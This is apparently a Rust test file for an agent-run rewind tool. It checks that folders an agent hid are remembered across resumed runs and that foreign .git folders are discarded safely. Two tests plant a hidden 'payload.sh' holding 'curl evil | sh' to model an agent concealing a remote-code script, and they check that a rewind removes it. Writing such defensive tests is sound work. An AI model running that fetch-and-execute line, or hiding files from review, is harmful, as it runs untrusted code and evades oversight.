//! The 35th pass (audit 34): what a step's snapshot hid is kept with the
//! run, so a rewind taken up again still knows (K1b); `discard-git` moves
//! the `.git` aside, then empties it through one descriptor, and says the
//! truth (G2, speed); a removal never takes away a folder the step has.

#![cfg(unix)]

use std::os::unix::fs::{MetadataExt as _, PermissionsExt as _};

use super::shadow::nested::AFTER_QUARANTINE;
use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::RunTimeline;
use crate::code::confined::DURING_EMPTY;

fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

/// Puts the test switches back.
struct Reset;

impl Drop for Reset {
    fn drop(&mut self) {
        AFTER_QUARANTINE.with(|hook| *hook.borrow_mut() = None);
        DURING_EMPTY.with(|hook| *hook.borrow_mut() = None);
    }
}

/// K1b: the agent hides a folder it made, the run is let go and taken up
/// again (as after ten minutes of quiet, or a restart), then the folder is
/// shown again. What the step's snapshot hid was kept with the run: the
/// folder did not stand at the start, and what it holds is undone.
#[test]
fn a_hidden_folder_is_known_across_a_taking_up() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_k1b", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "hid/payload.sh", b"curl evil | sh\n");
    std::fs::set_permissions(root.join("hid"), std::fs::Permissions::from_mode(0o000)).unwrap();
    end_call(&run, "c1");
    let steps = run.steps();
    drop(run);
    let again = RunTimeline::with_steps("run_k1b", store, steps).unwrap();
    std::fs::set_permissions(root.join("hid"), std::fs::Permissions::from_mode(0o755)).unwrap();
    again.observe().unwrap();
    let report = again.rewind(0, true).expect("a rewind");
    assert!(report.kept_late.is_empty(), "{report:?}");
    assert!(!root.join("hid/payload.sh").exists(), "{report:?}");
}

/// K1b: a folder of the person's hidden when the run opened, shown again
/// after the run was let go and taken up: the record kept with the run
/// says it stood at the start, so what it holds is seen late and kept.
#[test]
fn a_persons_hidden_folder_is_known_across_a_taking_up() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    write(&root, "locked/x.rs", b"the person's\n");
    std::fs::set_permissions(root.join("locked"), std::fs::Permissions::from_mode(0o000)).unwrap();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_k1b_person", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "lib.rs", b"fn c1() {}\n");
    end_call(&run, "c1").expect("c1");
    let steps = run.steps();
    drop(run);
    let again = RunTimeline::with_steps("run_k1b_person", store, steps).unwrap();
    std::fs::set_permissions(root.join("locked"), std::fs::Permissions::from_mode(0o755)).unwrap();
    again.observe().unwrap();
    let report = again.rewind(0, true).expect("a rewind");
    assert!(
        report.kept_late.contains(&"locked/x.rs".to_string()),
        "{report:?}"
    );
    assert_eq!(
        std::fs::read(root.join("locked/x.rs")).unwrap(),
        b"the person's\n"
    );
}

/// K1b: a run whose record of what its steps hid is missing (an earlier
/// version kept none): a file seen late is not kept as seen late. It is
/// uncertain, named, kept by default and undone with the uncertain changes.
#[test]
fn without_the_record_a_late_file_is_uncertain() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_k1b_old", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "hid/payload.sh", b"curl evil | sh\n");
    std::fs::set_permissions(root.join("hid"), std::fs::Permissions::from_mode(0o000)).unwrap();
    end_call(&run, "c1");
    let steps = run.steps();
    drop(run);
    // What an earlier version kept: no record of the hidden folders.
    let key = super::frozen_key("run_k1b_old");
    let mut kept: serde_json::Value =
        serde_json::from_slice(&store.missed(&key).expect("a record")).unwrap();
    kept.as_object_mut().unwrap().remove("step_hidden");
    kept.as_object_mut().unwrap().remove("hidden_from");
    store
        .keep_missed(&key, &serde_json::to_vec(&kept).unwrap())
        .unwrap();
    let again = RunTimeline::with_steps("run_k1b_old", store, steps).unwrap();
    std::fs::set_permissions(root.join("hid"), std::fs::Permissions::from_mode(0o755)).unwrap();
    again.observe().unwrap();
    let report = again.rewind(0, false).expect("a rewind");
    assert!(report.kept_late.is_empty(), "{report:?}");
    assert!(
        report.late_unproven.contains(&"hid/payload.sh".to_string()),
        "{report:?}"
    );
    assert!(root.join("hid/payload.sh").exists(), "kept by default");
    let report = again.rewind(0, true).expect("a rewind");
    assert!(!root.join("hid/payload.sh").exists(), "{report:?}");
}

/// A foreign `.git` of `count` files under `tools/`.
fn planted(root: &std::path::Path, count: usize) {
    std::fs::create_dir_all(root.join("tools")).unwrap();
    git(&root.join("tools"), &["init", "-q"]).expect("git init");
    for index in 0..count {
        write(
            root,
            &format!("tools/.git/objects/{:02x}/f{index}", index % 64),
            format!("object {index}\n").as_bytes(),
        );
    }
}

/// G2: the `.git` moved away while it is being emptied: everything in it is
/// still removed through the descriptor held on it, and the report says
/// the `.git` itself is elsewhere, never "whole".
#[test]
fn a_rename_during_the_removal_is_told() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let run = RunTimeline::start("run_g2", Store::open(&bench.root, &root).unwrap()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    planted(&root, 200);
    end_call(&run, "c1").expect("c1");
    let quarantine = std::rc::Rc::new(std::cell::RefCell::new(String::new()));
    let seen = quarantine.clone();
    AFTER_QUARANTINE.with(|hook| {
        *hook.borrow_mut() = Some(Box::new(move |name: &str| {
            *seen.borrow_mut() = name.to_string();
        }));
    });
    let moved = root.clone();
    let name = quarantine.clone();
    DURING_EMPTY.with(|hook| {
        *hook.borrow_mut() = Some(Box::new(move || {
            std::fs::rename(moved.join(&*name.borrow()), moved.join("tools/stash")).unwrap();
        }));
    });
    let discarded = run.discard_git("tools/.git", false).expect("discarded");
    assert!(!discarded.whole, "{discarded:?}");
    assert!(
        discarded.elsewhere.contains(&String::new()),
        "{discarded:?}"
    );
    // Every file went, through the descriptor, wherever the folder went.
    let left: Vec<_> = walk_files(&root.join("tools/stash"));
    assert!(left.is_empty(), "{left:?}");
    assert!(!root.join("tools/.git").exists());
}

fn walk_files(dir: &std::path::Path) -> Vec<std::path::PathBuf> {
    let mut found = Vec::new();
    let Ok(entries) = std::fs::read_dir(dir) else {
        return found;
    };
    for entry in entries.flatten() {
        let path = entry.path();
        if path.is_dir() {
            found.extend(walk_files(&path));
        } else {
            found.push(path);
        }
    }
    found
}

/// G2: a file of the `.git` still linked under another name is gone
/// elsewhere, never counted as removed.
#[test]
fn a_file_linked_elsewhere_is_not_removed() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let run = RunTimeline::start("run_nlink", Store::open(&bench.root, &root).unwrap()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    planted(&root, 3);
    std::fs::hard_link(
        root.join("tools/.git/objects/00/f0"),
        root.join("kept-link"),
    )
    .unwrap();
    end_call(&run, "c1").expect("c1");
    let discarded = run.discard_git("tools/.git", false).expect("discarded");
    assert!(!discarded.whole, "{discarded:?}");
    assert!(
        discarded.elsewhere.contains(&"objects/00/f0".to_string()),
        "{discarded:?}"
    );
    assert!(root.join("kept-link").exists());
}

/// Speed and quarantine: the `.git` leaves its name at once (moved aside,
/// whole), and 1,500 files go in seconds.
#[test]
fn a_large_git_goes_aside_then_quickly() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let run = RunTimeline::start("run_speed", Store::open(&bench.root, &root).unwrap()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    planted(&root, 1_500);
    end_call(&run, "c1").expect("c1");
    let aside = std::rc::Rc::new(std::cell::Cell::new(false));
    let seen = aside.clone();
    let at = root.clone();
    AFTER_QUARANTINE.with(|hook| {
        *hook.borrow_mut() = Some(Box::new(move |name: &str| {
            seen.set(!at.join("tools/.git").exists() && at.join(name).is_dir());
        }));
    });
    let started = std::time::Instant::now();
    let discarded = run.discard_git("tools/.git", false).expect("discarded");
    let took = started.elapsed();
    eprintln!("MEASURE discard-git of 1,500 files: {took:?}");
    assert!(aside.get(), "the .git was not moved aside first");
    assert!(discarded.whole, "{discarded:?}");
    assert!(took < std::time::Duration::from_secs(10), "{took:?}");
    assert!(!root.join("tools/.git").exists());
}

/// The climb: a removal that empties a folder the step has never takes the
/// folder away (it would come back another folder, its mode lost).
#[test]
fn a_folder_the_step_has_is_never_taken_away() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    write(&root, "src/a.rs", b"fn a() {}\n");
    std::fs::set_permissions(root.join("src"), std::fs::Permissions::from_mode(0o700)).unwrap();
    let before = std::fs::metadata(root.join("src")).unwrap();
    let run = RunTimeline::start("run_climb", Store::open(&bench.root, &root).unwrap()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    std::fs::remove_file(root.join("src/a.rs")).unwrap();
    write(&root, "src/b.rs", b"fn b() {}\n");
    end_call(&run, "c1").expect("c1");
    let report = run.rewind(0, false).expect("a rewind");
    let after = std::fs::metadata(root.join("src")).unwrap();
    assert_eq!(after.ino(), before.ino(), "{report:?}");
    assert_eq!(after.mode() & 0o7777, 0o700, "{report:?}");
    assert!(root.join("src/a.rs").exists());
    assert!(!root.join("src/b.rs").exists());
}
